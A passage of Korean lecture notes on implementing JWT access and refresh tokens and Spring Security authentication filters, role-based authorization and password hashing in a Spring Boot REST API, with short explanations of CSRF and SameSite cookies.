  - 없애려면 "못 쓰는 토큰 목록(블랙리스트)"을 만들고, 요청마다 DB 에서 그 목록을 확인해야 한다.
  - 그러면 엑세스 토큰의 장점(DB 를 안 보고 빠르게 확인)이 사라진다.

## 78강 - 리프레시 토큰이 필요한 이유
- 핵심: 엑세스 토큰이 끝날 때마다 다시 로그인하면 불편하다 → 오래 가는 리프레시 토큰으로 새 엑세스 토큰을 받는다.
- 우리 프로젝트에서는 apiKey 가 리프레시 토큰 역할이다.
- 계산 문제 (엑세스 토큰 5분, 리프레시 토큰 20분, 1초에 한 번 요청, 0분에 로그인)
  - 리프레시 토큰 사용 : 4번 (5분, 10분, 15분, 20분)
  - 로그인이 유지되는 최대 시간 : 25분 (20분에 받은 마지막 엑세스 토큰이 5분 더 간다)
  - 엑세스 토큰 사용 : 1,500번 (25분 × 60번)

## 79강 - 리프레시 토큰을 다루는 두 가지 방법
- 정석 : 리프레시 토큰에도 수명이 있고, 엑세스 토큰을 새로 받을 때 리프레시 토큰도 같이 바꾼다. 보안은 더 좋지만 코드가 어렵고, 동시에 여러 번 갱신 요청이 가면 꼬일 수 있다.
- 강사 방법(우리가 쓰는 것) : 리프레시 토큰은 수명이 없고 바꾸지 않는다. 엑세스 토큰만 새로 받는다. 코드가 쉽고 동시 요청에도 안 꼬인다. 실무에서도 많이 쓴다.

## 80강 - 엑세스 토큰 vs 리프레시 토큰, 되도록 엑세스 토큰을 쓰자
- 엑세스 토큰 : 클라이언트만 보관. DB 를 안 보고 확인하니 아주 빠르다. 수명이 끝나면 새로 받아야 한다.
- 리프레시 토큰(apiKey) : 클라이언트와 서버(DB) 둘 다 보관. 쓸 때마다 DB 를 봐야 해서 느리다. 수명이 없다.
- 결론: 평소에는 엑세스 토큰으로 인증하고, 리프레시 토큰은 엑세스 토큰이 끝났을 때만 쓴다.

## 81강 - apiKey 가 틀려도 accessToken 만 올바르면 성공
- 핵심: accessToken 이 진짜면 apiKey 는 보지도 않는다는 것을 테스트로 못 박았다.
- 테스트 2개 추가 (글 쓰기)
  - 헤더 : `Authorization: Bearer wrong-api-key {올바른 accessToken}` → 201
  - 쿠키 : apiKey 쿠키는 틀린 값, accessToken 쿠키는 올바른 값 → 201

## 82강 - 엑세스 토큰으로 인증해도 아직 findById 를 한다
- 핵심: 75강에서 임시로 넣은 `memberService.findById(id)` 때문에, 엑세스 토큰을 써도 요청마다 DB 를 본다. 이러면 엑세스 토큰을 쓰는 의미가 없다 → 84강에서 고친다.

## 83강 - 트랜잭션이 겹쳐도 가장 바깥쪽 것만 작동한다
- 핵심: 컨트롤러에 `@Transactional` 이 있고 그 안에서 부른 서비스에도 있으면, 새로 시작하지 않고 바깥쪽(먼저 시작한) 트랜잭션 하나에 합쳐진다.
- 트랜잭션 : "이 작업들을 한 묶음으로 처리할게"라는 약속. 중간에 문제가 생기면 처음 상태로 되돌린다.
- 영속성 컨텍스트 : 엔티티(데이터)를 잠깐 기억해 두는 공간. 트랜잭션이 시작될 때 생기고, 끝날 때(커밋/롤백) 같이 사라진다.

## 84강 - DB 를 거치지 않고 토큰 내용만으로 회원 객체 만들기
- 핵심: 엑세스 토큰이 진짜면 그 안의 id, username 으로 `new Member(id, username)` 을 바로 만든다. DB 조회가 사라졌다.
- 코드
  - `Member(int id, String username)` 생성자 추가
  - `Rq.getActor()` : `memberService.findById(id)` → `new Member(id, username)`
- 084-2 : `Member` 가 부모(`BaseEntity`)의 `id` 를 직접 건드리지 않게 했다. `id` 는 다시 `private` 으로 두고 `@Setter(PROTECTED)` 를 붙여, 자식 클래스만 `setId(id)` 로 넣을 수 있다.
- 주의: 이렇게 만든 회원은 DB 에서 꺼낸 것이 아니라 "껍데기"다. id 와 username 말고는 비어 있다.

## 85강 - 글 작성 응답에 작성자 이름이 필요해서 다시 findById
- 핵심: 84강의 껍데기 회원에는 이름이 없다. 글 작성 응답(PostDto)에는 작성자 이름이 들어가야 해서, 글 작성에서만 `memberService.findById(rq.getActor().getId())` 로 진짜 회원을 다시 꺼낸다.
- 쿠키에 토큰을 넣는다면 토큰 내용(claims)을 많이 넣으면 안 좋은 이유 : 쿠키는 모든 요청에 자동으로 따라간다. 토큰이 커지면 요청마다 오가는 양이 늘어난다. 꼭 필요한 것만 넣는다.

## 86강 - 토큰에 name 까지는 넣자
- 핵심: 이름은 거의 모든 응답에 쓰이니 토큰에 넣는 것이 이득이다. 85강에서 넣었던 findById 를 다시 뺄 수 있다.
- 순서
  - 086 : 테스트 먼저. 토큰에서 꺼낸 내용에 `name` 도 있는지 확인
  - 086-2 : `AuthTokenService.genAccessToken` 과 `payload` 에 `name` 추가
  - 086-3 : `Member(int id, String username, String name)`, `setName` 추가. `Rq.getActor()` 가 이름까지 넣어서 만든다. 글 작성은 다시 `rq.getActor()` 만 쓴다.
- 주의: 쿼리를 줄이려고 정보를 덜 주면 안 된다. 응답에 무엇을 담을지는 클라이언트와의 약속이라, 쿼리 수와 부딪히면 약속이 먼저다. 쿼리가 여러 번 나가는 것 자체는 문제가 아니고, 각각을 빠르게 만들면 된다.

## 87강 - 최신 정보가 꼭 필요하면 토큰을 믿지 말고 DB 를 본다
- 핵심: 내 정보 조회(`/me`)는 `memberService.findById(rq.getActor().getId())` 로 DB 에서 다시 꺼낸다.
- 왜: 토큰 안의 정보는 토큰을 만들 때의 것이다. 그 뒤에 이름을 바꿨어도 토큰에는 옛 이름이 남아 있다. 내 정보처럼 최신이어야 하는 곳에서는 DB 가 정답이다.

## 88강 - 엑세스 토큰이 끝났으면 apiKey 로 새로 만들어 응답에 실어 준다
- 핵심: 요청에 엑세스 토큰이 있었는데 가짜거나 만료됐으면, apiKey 로 회원을 찾은 뒤 새 엑세스 토큰을 만들어 준다. 클라이언트는 다시 로그인할 필요가 없다.
- 어디에 실어 주나
  - 쿠키 : `accessToken` 쿠키를 새 값으로 (브라우저는 알아서 바뀐다)
  - 응답 헤더 : `Authorization: 새 토큰` (앱, 포스트맨용)
- 코드 (`Rq.getActor()`)
  - `isAccessTokenExists`, `isAccessTokenValid` 두 가지를 기억해 둔다
  - 토큰이 있었는데 유효하지 않았으면 `memberService.genAccessToken(member)` → `setCookie`, `setHeader`
  - `setHeader(name, value)` 추가
- 순서: 088 테스트 먼저(틀린 토큰으로 `/me` 요청 → 응답 헤더와 쿠키에 새 토큰) → 088-2 구현
- 갱신을 누가 하느냐
  - 프론트가 할 때 : 요청마다 "401 이면 새로 받고 다시 요청" 코드를 넣어야 한다. 아주 불편하다.
  - 백이 할 때(헤더) : 요청마다 apiKey 와 accessToken 을 헤더에 같이 보낸다. 응답 헤더에 새 토큰이 있으면 바꿔 저장한다.
  - 백이 할 때(쿠키) : 프론트는 신경 쓸 게 없다. 쿠키가 알아서 따라가고 알아서 바뀐다. 토큰을 로컬 스토리지에 둘 필요도 없어서 가장 안전하고 편하다.
- 포스트맨: 모든 요청의 Post Response Script 에서, 응답 헤더 `Authorization` 이 있으면 컬렉션 변수 `accessToken` 을 바꾼다.

## 89강 - 정말로 만료되면 재발급되는지 확인
- 핵심: 엑세스 토큰 수명을 10초로 줄여서(089), 10초 뒤 요청에서 새 토큰이 오는지 눈으로 확인하고, 다시 20분으로 되돌렸다(089-2).
- 설정: `application.yaml` 의 `custom.accessToken.expirationSeconds`

## 60~89강 정리 (3부 끝: 엑세스 토큰)
| 문제 | 해결 |
| --- | --- |
| apiKey 로 인증하면 요청마다 DB 를 본다 | 63~75강 엑세스 토큰(JWT) → 84강 토큰 내용만으로 회원 객체 생성 |
| 엑세스 토큰은 훔쳐 가도 못 막는다 | 77강 수명을 짧게(20분) |
| 수명이 끝날 때마다 다시 로그인해야 한다 | 78~80강 apiKey 가 리프레시 토큰 역할 → 88강 자동 재발급 |
| 껍데기 회원에는 이름이 없다 | 86강 토큰에 name 추가 |
| 토큰 안의 정보는 옛것일 수 있다 | 87강 최신이 필요하면 DB 조회 |
- 남은 문제: 인증/인가 코드가 컨트롤러 안에 흩어져 있다 → 4부 스프링 시큐리티

# 4부 - 스프링 시큐리티

## 90강 - 관리자용 회원 다건조회
- 핵심: `GET /api/v1/adm/members` → 전체 회원 목록. 관리자용 기능은 주소에 `adm` 을 넣어 구분한다.
- 왜: 뒤에서 "관리자만 가능"을 연습하려면 관리자용 기능이 먼저 있어야 한다.
- 순서
  - 090 : `ApiV1AdmMemberController.getItems()`, `MemberService.findAll()`
  - 090-2 : `MemberWithUsernameDto` 추가(MemberDto + username). 관리자는 아이디도 봐야 한다. 일반 MemberDto 에 넣으면 누구나 보는 곳에도 아이디가 나가서 따로 만들었다.
  - 090-3 : 테스트 추가. 구현을 먼저 했더라도 뒤늦게라도 테스트는 붙인다.
- 시큐리티가 없다면: 관리자용 기능마다 "인증(`rq.getActor()`) + 관리자인지 확인"을 똑같이 써넣어야 한다.

## 91강 - 내 정보 응답을 간단하게, username 추가
- 핵심: `/me` 가 "결과코드·메시지·데이터"로 감싸지 않고 `MemberWithUsernameDto` 를 바로 돌려준다.
- 왜: 조회는 성공하면 정보만 주면 된다. 본인 것이니 아이디도 보여 준다.
- 순서: 091 테스트 먼저(`$.data.id` → `$.id`, `$.username` 추가) → 091-2 구현

## 92강 - 관리자용 회원 단건조회
- 핵심: `GET /api/v1/adm/members/{id}` → 회원 한 명 (아이디 포함)
- 순서: 092 테스트 먼저 → 092-2 `getItem(@PathVariable int id)` 구현

## 93강 - 관리자용 기능은 관리자만
- 핵심: 관리자가 아니면 403 `403-1` "권한이 없습니다."
- 코드
  - `Member.isAdmin()` : 아이디가 `system` 또는 `admin` 이면 관리자
  - 컨트롤러의 두 기능 맨 앞에 `Member actor = rq.getActor(); if (!actor.isAdmin()) throw new ServiceException("403-1", ...)`
- 순서: 093 테스트 먼저(기존 조회는 admin 의 열쇠로, user1 의 열쇠로 요청하면 403) → 093-2 구현
- 아쉬운 점: 같은 검사를 기능마다 복사해 넣는다.

## 94강 - 관리자용 글 통계
- 핵심: `GET /api/v1/adm/posts/count` → `{ "all": 글 개수 }`
- 순서: 094 빈 컨트롤러 + 테스트 → 094-2 구현(`AdmPostCountResBody`) → 094-3 관리자 검사 추가(또 복사)

## 95강 - 입구에서 빨리 막을수록 뒤가 간단해진다
- 핵심: 자격 없는 요청을 컨트롤러에 들어오기 전에 돌려보내면, 컨트롤러는 "할 일"만 쓰면 된다. 지금은 기능마다 검사가 들어 있어 지저분하다.

## 96강 - 스프링 시큐리티 설치 → 전부 잠긴다
- 핵심: 의존성(`spring-boot-starter-security`, 테스트용 `-security-test`)만 넣어도 시큐리티가 기본 설정으로 움직여서, 로그인하지 않은 모든 요청을 막는다.
- 결과: 컨트롤러를 부르는 테스트 33개가 실패한다. 시큐리티는 우리의 apiKey, 엑세스 토큰을 모르고 자기 방식대로만 움직이기 때문이다.
- 스프링 시큐리티란: "누가 요청했는지"와 "그 사람이 이 기능을 써도 되는지"를 대신 확인해 주는 도구. 인증은 우리 방식으로 바꿔 끼울 수 있다(JWT 를 쓰면 보통 그렇게 한다).
- 직접 구현 vs 시큐리티
  - 직접 : 컨트롤러마다 if 문. 바꾸려면 여러 곳을 고쳐야 한다.
  - 시큐리티 : 설정 한 곳에 규칙을 적는다(선언적). 컨트롤러에 닿기 전에 필터에서 처리한다.

## 97강 - 시큐리티 설정 : 일단 전부 허용
- 핵심: `SecurityConfig` 를 만들어 모든 주소를 허용했다. 96강에서 잠긴 것을 풀고, 앞으로 필요한 곳만 잠가 나간다.
- 설정 세 가지
  - 주소별 규칙 : `.requestMatchers("/**").permitAll()`
  - `frameOptions` 를 sameOrigin 으로 : h2-console 은 화면 안에 화면을 넣는 방식이라 풀어 줘야 보인다.
  - `csrf` 끄기 : 켜져 있으면 글 작성 같은 요청이 전용 확인값 없이는 거절된다.

## 98강 - REST API 에서 csrf 방어를 꺼도 되는 이유, 쿠키의 SameSite
- csrf 란: 내가 로그인한 채로 다른 사이트에 들어갔을 때, 그 사이트가 몰래 우리 서버로 요청을 보내는 공격. 쿠키가 자동으로 따라가는 점을 노린다.
- 쿠키의 SameSite
  - None : 다른 사이트에서 보낸 요청에도 쿠키가 따라간다 (가장 위험)
  - Lax : 같은 사이트는 다 되고, 다른 사이트에서는 링크 클릭 같은 GET 에만 따라간다 (요즘 브라우저의 기본값)
  - Strict : 같은 사이트에서만 따라간다
- 안전하려면 지킬 것
  - 글 작성·삭제 같은 변경은 GET 이 아니라 POST, PUT, DELETE 로
  - CORS 로 허용할 도메인을 엄격하게
- 인증 정보를 어디에 둘까
  - 프론트와 백의 도메인을 맞출 수 있으면(www.slog.gg, api.slog.gg) : HttpOnly 쿠키(SameSite Lax). fetch 에 `credentials: "include"` 필수
  - 그 밖에는 : 로컬 스토리지에 두고 Authorization 헤더로 직접 보낸다

## 99강 - 시큐리티가 잘 작동하면 어떻게 되나 (미리 보기)
- 지금: 요청 → 컨트롤러 실행 → 그 안에서 인증, 인가
- 바라는 것: 요청 → 시큐리티가 인증, 인가 → 컨트롤러 실행. 컨트롤러에서 `rq`, `getActor()`, `isAdmin()` 검사가 모두 사라진다.
- 시큐리티가 모르는 것: 우리 DB(Member), JWT(accessToken), apiKey, 둘을 같이 쓴다는 것, 헤더와 쿠키를 둘 다 받는다는 것 → 우리가 알려 줘야 한다.

## 100강 - 시큐리티는 컨트롤러보다 먼저 움직인다
- 필터 : 요청이 서버에 오면 가장 먼저 가로채서 검사하는 곳. 학교 정문의 경비 아저씨. 시큐리티의 인증/인가는 여기서 한다.
- 인터셉터 : 필터 다음, 컨트롤러 직전. 교실 앞의 선생님.
- 권한이 없으면 컨트롤러는 아예 실행되지 않는다.

## 101강 - 우리가 시큐리티에 맞춰야 한다
- 핵심: 시큐리티는 보안을 위해 자기 방식대로 움직인다. 시큐리티를 우리 코드에 맞추는 게 아니라, 우리 인증 결과를 시큐리티가 알아듣는 모양으로 바꿔서 건네야 한다.

## 102강 - 인증됐는지 최종 판단하는 필터가 있다
- 핵심: 시큐리티의 많은 필터 중 `UsernamePasswordAuthenticationFilter` 가 인증 여부를 본다. 그 필터보다 **앞에서** 우리 필터가 먼저 움직여, 우리 방식으로 인증하고 결과를 시큐리티가 아는 모양으로 바꿔 둬야 한다.
- 순서: 요청 → 우리 필터 → 시큐리티의 인증 → 인가 → 컨트롤러

## 103강 - 타임리프 때보다 REST API 에서 시큐리티 작업이 많은 이유
- 타임리프(화면을 서버가 만드는 방식) : 폼 로그인, 세션, 쿠키를 시큐리티가 기본으로 다 해 준다.
- REST API + JWT : 토큰을 헤더로 주고받는 것은 시큐리티의 기본 방식이 아니다 → 필터를 만들고 인증 정보를 바꿔 주는 일을 우리가 해야 한다.

## 104강 - 비밀번호 암호화
- 핵심: 비밀번호를 그대로 저장하지 않고 암호화해서 저장한다.
- 왜
  - 해킹당해도 원래 비밀번호가 드러나지 않는다
  - 내부 직원(개발자)도 볼 수 없다
  - 법으로 정해져 있다
- 되돌릴 수 없는 암호화를 쓴다 : 암호화된 값에서 원래 비밀번호를 알아낼 수 없다. 로그인할 때는 입력한 비밀번호를 같은 방식으로 처리해서 저장된 값과 맞는지만 본다.
- 코드
  - `PasswordEncoder` 등록 : `new BCryptPasswordEncoder()`
  - `MemberService.join` : `password = passwordEncoder.encode(password)`
  - `MemberService.checkPassword(member, password)` : `passwordEncoder.matches(입력값, 저장값)` 이 아니면 401
  - 로그인 컨트롤러 : `equals` 비교 → `memberService.checkPassword(...)`
- 주의
  - 예전 `db_dev` 에 남은 회원은 비밀번호가 암호화되지 않아 로그인이 안 된다 → `db_dev.mv.db` 를 지우고 다시 실행
  - 비밀번호가 틀렸을 때 결과코드가 `401-2` 에서 `401-1` 로 바뀌었다

## 105강 - 우리 필터 추가 (UsernamePasswordAuthenticationFilter 앞에)
- 핵심: 모든 요청이 거쳐 가는 우리만의 필터 `CustomAuthenticationFilter` 를 만들어 시큐리티에 끼웠다. 아직은 요청 주소를 기록만 하고 통과시킨다.
- 순서
  - 105 : `OncePerRequestFilter` 를 물려받아 `doFilterInternal` 작성. `filterChain.doFilter(request, response)` 가 "통과, 다음으로".
  - 105-2 : `SecurityConfig` 에 `.addFilterBefore(customAuthenticationFilter, UsernamePasswordAuthenticationFilter.class)`
  - 105-3 : `System.out.println` → `logger.debug` (그런데 화면에 안 나온다)
  - 105-4 : `application.yaml` 에 `logging.level.com.back: DEBUG` → 이제 나온다

## 106강 - 로그 레벨
- 핵심: 스프링 부트의 기본은 INFO 라서 DEBUG 로그는 안 보인다. 개발/테스트 때는 DEBUG 로 낮춘다.
- 레벨(자세한 순) : TRACE → DEBUG → INFO(기본) → WARN → ERROR → FATAL
- 정한 레벨과 그보다 심각한 것만 나온다. 운영에서는 보통 INFO 이상만.

## 107강 - 필터로 실험
- 핵심: 필터는 요청을 통과시킬 수도, 컨트롤러에 가기 전에 직접 응답하고 끝낼 수도 있다.
- 실험 1(107) : `/api/` 로 시작하면 필터가 바로 404 를 돌려주고 `return` → 컨트롤러에 닿지 않는다
- 실험 2(107-2) : `filterChain.doFilter(...)` 를 지움 → 모든 요청이 필터에서 멈춘다
- 107-3 : 원상복구
- 정리: `filterChain.doFilter` 를 부르면 통과, 안 부르면 거기서 끝.

## 108강 - 인증이 필요 없는 요청은 통과, apiKey 와 accessToken 꺼내기
- 핵심: 필터가 요청에서 apiKey 와 accessToken 을 꺼낸다. (아직 기록만)
- 필터의 순서
  1. `/api/` 로 시작하지 않으면 통과
  2. 로그인, 로그아웃, 가입 주소면 통과
  3. `Authorization` 헤더가 있으면 거기서, 없으면 쿠키에서 꺼낸다 (`Rq` 의 `getHeader`, `getCookieValue` 를 public 으로 열어서 빌려 쓴다)
- 108-2 : `PasswordEncoder` 등록을 `SecurityConfig` 에서 `AppConfig` 로 옮겼다 → 109강의 오류 때문

## 109강 - 순환참조 오류
- 핵심: 빈(스프링이 만들어 주는 객체)들이 서로를 필요로 해서 원을 그리면 아무것도 먼저 만들 수 없다.
- 이번에 생긴 원
  - `CustomAuthenticationFilter` 는 `Rq` 가 필요
  - `Rq` 는 `MemberService` 가 필요
  - `MemberService` 는 `PasswordEncoder` 가 필요한데, 그게 `SecurityConfig` 안에 있었다
  - `SecurityConfig` 는 `CustomAuthenticationFilter` 가 필요 → 처음으로 돌아온다
- 해결: `PasswordEncoder` 를 원 밖(`AppConfig`)으로 뺐다.

## 110강 - 필터는 로그인하지 않은 요청도 통과시켜야 한다
- 핵심: apiKey 도 accessToken 도 없으면 필터는 그냥 통과시킨다.
- 왜: 글 목록처럼 로그인 없이 되는 기능이 있다. 필터는 "신분증 확인"만 하고, 들여보낼지 말지는 시큐리티의 규칙이 정한다.

## 111강 - 둘 중 하나라도 있으면 필터에서 인증
- 핵심: 필터가 꺼낸 열쇠로 회원을 알아낸다. `Rq.getActor()` 가 하던 일과 똑같다(중복). 나중에 `Rq` 쪽을 지울 예정 — 인증은 요청당 한 번, 필터에서만 하면 되니까.
- 필터의 순서
  1. accessToken 이 있고 진짜면 그 안의 id, username, name 으로 회원 객체를 만든다
  2. 못 만들었으면 apiKey 로 DB 에서 찾는다. 없으면 401-3
  3. accessToken 이 있었는데 유효하지 않았으면 새로 만들어 쿠키와 응답 헤더에 싣는다 (`Rq.setHeader` 를 public 으로)
- 결과: 테스트 `t11`(틀린 apiKey 로 글 쓰기) 실패. 필터에서 던진 예외를 받아 줄 곳이 없다.

## 112강 - 틀린 apiKey 는 컨트롤러 전에 입구컷, 필터의 예외는 직접 처리
- 핵심: 필터는 컨트롤러보다 앞이라 `GlobalExceptionHandler` 가 닿지 않는다. 필터가 직접 try-catch 로 잡아서 응답을 써 줘야 한다.
- 코드
  - 하던 일을 `work(...)` 로 옮기고, `doFilterInternal` 에서 `try { work(...) } catch (ServiceException e) { ... }`
  - catch 안에서 `response.setStatus(...)`, `response.getWriter().write(...)` 로 `resultCode`, `msg` 를 직접 쓴다
- 테스트 `t11` : "컨트롤러의 write 까지 갔는지" 확인하던 두 줄을 지웠다. 이제 컨트롤러에 닿기 전에 거절되는 것이 맞다 → 통과

## 113강 - 우리 필터를 UsernamePasswordAuthenticationFilter 앞에 두는 이유
- 시큐리티의 기본 순서: 요청 → `UsernamePasswordAuthenticationFilter`(인증) → 인가 → 컨트롤러
  - 이 필터는 우리 방식(apiKey, accessToken)을 모른다.
- 우리가 원하는 순서: 요청 → **우리 필터(우리 방식으로 인증 + 시큐리티가 아는 모양으로 저장)** → `UsernamePasswordAuthenticationFilter`(이미 인증됐으면 통과) → 인가 → 컨트롤러
- 이 시점에 아직 안 한 것: "시큐리티가 아는 모양으로 저장" → 114강

## 114강 - 인증에 성공했다고 시큐리티에 알려 주기
- 핵심: 필터 끝에서 인증 정보를 만들어 `SecurityContextHolder.getContext().setAuthentication(authentication)` 으로 넣는다. 이 줄 이후로 시큐리티는 이 요청을 인증된 사용자의 요청으로 본다.
- 왜: 시큐리티는 `Member` 를 모른다. 우리 방식으로 신원 확인에 성공해도 시큐리티는 그 사실을 모르니 손으로 알려 줘야 한다.
- 코드
  - `UserDetails user = new User(username, "", List.of())`
  - `Authentication authentication = new UsernamePasswordAuthenticationToken(user, user.getPassword(), user.getAuthorities())`
- SecurityContext : "이 요청을 보낸 사람이 누구인지" 적어 두는 임시 메모장
  - 요청이 들어오면 비어 있다 → 인증하면서 적는다 → 인가할 때 읽는다 → 요청이 끝나면 지워진다
  - 요청마다 따로 있어서, 여러 명이 동시에 요청해도 섞이지 않는다

## 115강 - SecurityUser : id 와 이름까지 담는 사용자 상자
- 핵심: 시큐리티의 기본 `User` 에는 아이디·비밀번호·권한만 들어간다. `User` 를 물려받아 `id`, `name` 칸을 더한 `SecurityUser` 를 만들었다.
- 왜: 나중에 이 상자만 보고 회원 객체를 다시 만들 수 있게 하려고.
- 비밀번호 자리에는 빈 글자 `""` 를 넣는다. 우리 방식에서는 쓸 일이 없다.

## 116강 - JWT 방식에서는 시큐리티의 인가 기능만 쓴다
- 오해: "비밀번호가 비어 있는데 시큐리티가 어떻게 인증하지?"
- 진실: 인증은 시큐리티가 하지 않는다. 우리가 우리 방식으로 한다. 115강의 `user` 는 인증에 쓰는 재료가 아니라, 이미 인증된 회원을 시큐리티가 아는 모양으로 바꾼 것일 뿐이다.
- 인가만 시큐리티 방식을 따른다.

## 117강 - 시큐리티가 말하는 인증, 인가, 로그인
- 인증 : 요청마다 "이 요청을 보낸 너는 누구니?"를 확인하는 일
- 인가 : 인증 뒤에 "네 권한으로 이 주소에 갈 수 있니?"를 확인하는 일
  - 시큐리티의 인가는 주소 접근 권한만 뜻한다. "글 작성자만 수정 가능"도 넓게는 인가지만, 시큐리티가 해 주는 인가가 아니다 → 우리가 직접 한다.
- 로그인 : 아이디·비밀번호를 서버에 보내 인증 정보(apiKey, accessToken)를 받는 일
- 인증과 로그인은 전혀 다르다.

## 118강 - 관리자인지 시큐리티에 알려 주기
- 핵심: 회원이 관리자면 권한 목록에 `ROLE_ADMIN` 을 넣어서 `SecurityUser` 를 만든다. 아니면 빈 목록.
- 코드: `member.isAdmin() ? List.of(new SimpleGrantedAuthority("ROLE_ADMIN")) : List.of()`
- 왜: 시큐리티가 관리자용 주소를 대신 막아 주려면(119강) 누가 관리자인지 알아야 한다.
- `ROLE_` 은 시큐리티의 약속이다. 규칙에서는 `hasRole("ADMIN")` 처럼 떼고 쓴다.

## 119강 - 관리자 검사를 시큐리티에 맡기고, 컨트롤러의 검사 코드를 지우기
- 핵심: 규칙 한 줄 `.requestMatchers("/api/*/adm/**").hasRole("ADMIN")` 이 관리자용 기능 전부를 지킨다.
- 순서
  - 119 : 규칙 추가
  - 119-2 : "권한 없음" 테스트에서 "컨트롤러까지 갔는지" 확인하던 줄 삭제 (이제 입구에서 거절)
  - 119-3 : 시큐리티가 거절할 때의 응답을 우리 모양으로 (`exceptionHandling`)
    - 로그인 안 함 (`authenticationEntryPoint`) : 401 `401-1` "로그인 후 이용해주세요."
    - 권한 없음 (`accessDeniedHandler`) : 403 `403-1` "권한이 없습니다."
  - 119-4 : 관리자용 컨트롤러 3곳의 `rq.getActor()` + `isAdmin()` 검사와 `Rq` 를 삭제
- 규칙은 위에서부터 먼저 맞는 것이 적용된다. `hasRole("ADMIN")` 줄이 `"/**"` 허용 줄보다 아래에 있으면 아무 효과가 없다.
- `*` 와 `**`
  - `*` : 한 칸만 아무거나 (`v1`, `v2`)
  - `**` : 그 뒤로 몇 칸이든 전부
  - `/api/*/adm/**` → `/api/v1/adm/members`, `/api/v1/adm/posts/count` 모두 해당. `/api/adm/...` 처럼 한 칸이 빠지면 해당 안 됨.

## 120강 - 로그인하지 않은 요청은 시큐리티가 입구컷
- 핵심: 규칙을 "전부 허용"에서 "API 는 기본이 로그인 필요, 예외만 허용"으로 뒤집었다.
- 규칙 (위에서부터)
  1. 글·댓글 조회(GET) 는 누구나 : `/api/*/posts`, `/api/*/posts/{id:\\d+}`, 댓글 목록·한 건
  2. 로그인, 로그아웃은 누구나
  3. 회원가입(`POST /api/*/members`)은 누구나
  4. `/api/*/adm/**` 는 관리자만
  5. 그 밖의 `/api/*/**` 는 로그인 필요 (`authenticated()`)
  6. 나머지(문서 화면, h2-console 등)는 누구나
- `HttpMethod.GET` 을 붙였기 때문에 같은 주소라도 작성·수정·삭제는 1번에 걸리지 않는다. `{id:\\d+}` 는 숫자만.
- 120-2 : "열쇠 없이 글 쓰기" 테스트에서 "컨트롤러까지 갔는지" 확인하던 줄 삭제
- 좋은 점: 새 기능을 만들 때 깜빡해도 기본이 잠김이라 안전하다.

## 121강 - 글 상세보기를 로그인한 사람만 보게 했다가 원상복구
- 핵심: 허용 목록에서 `"/api/*/posts/{id:\\d+}"` 한 줄만 빼면(121), 글 한 건 조회는 5번 규칙에 걸려 로그인이 필요해진다. 컨트롤러는 손대지 않는다.
- 결과: 로그인 없이 글 한 건을 조회하는 테스트 2개가 401 로 실패 → 규칙이 작동한다는 증거
- 121-2 : 다시 넣어서 원상복구

## 122강 - Rq.getActor 에서 자체 인증 제거
- 핵심: `Rq.getActor()` 의 인증 코드를 전부 지웠다. 필터가 알아낸 회원을 `rq.setActor(member)` 로 넣어 두고, `getActor()` 는 그걸 꺼내 주기만 한다.
- 왜: 111강부터 같은 인증을 필터에서 한 번, `getActor()` 에서 또 한 번 하고 있었다.
- 코드
  - `Rq` : `@Getter @Setter private Member actor;` 그리고 `MemberService` 의존 제거
  - 필터 : `rq.setActor(member);`
  - 컨트롤러의 `rq.getActor()` 호출은 그대로
- `@RequestScope` 가 다시 필수
  - `Rq` 에 `actor` 라는 요청별 값이 생겼다. `Rq` 가 하나뿐이면 동시에 들어온 요청끼리 회원이 섞인다.
  - 35강에서 뺄 수 있었던 것은 그때는 `Rq` 가 요청별 값을 담지 않았기 때문이다.
- 주의: 로그인하지 않은 요청에서는 `getActor()` 가 null 이다. "로그인 후 이용해주세요"는 이제 120강의 규칙이 맡는다.

## 90~122강 정리
| 문제 | 해결 |
| --- | --- |
| 관리자 검사를 기능마다 복사해 넣는다 | 118강 `ROLE_ADMIN` 부여 → 119강 규칙 한 줄 |
| 로그인했는지를 기능마다 확인한다 | 120강 "API 는 기본이 로그인 필요" |
| 비밀번호가 그대로 저장된다 | 104강 암호화 |
| 시큐리티가 우리 인증 방식을 모른다 | 105~112강 우리 필터 → 114강 시큐리티에 알려 주기 |
| 필터에서 난 예외를 받아 줄 곳이 없다 | 112강 필터에서 직접 응답 |
| 시큐리티가 거절할 때 응답 모양이 다르다 | 119강 `exceptionHandling` |
| 인증을 필터와 Rq 에서 두 번 한다 | 122강 Rq 의 인증 제거 |
- 요청이 처리되는 순서: 필터(누구인지) → 시큐리티 규칙(이 주소에 와도 되는지) → 컨트롤러(내 글인지 같은 세부 검사)
- 남은 것: 회원을 `Rq` 와 시큐리티 두 군데에 보관한다 → 123강
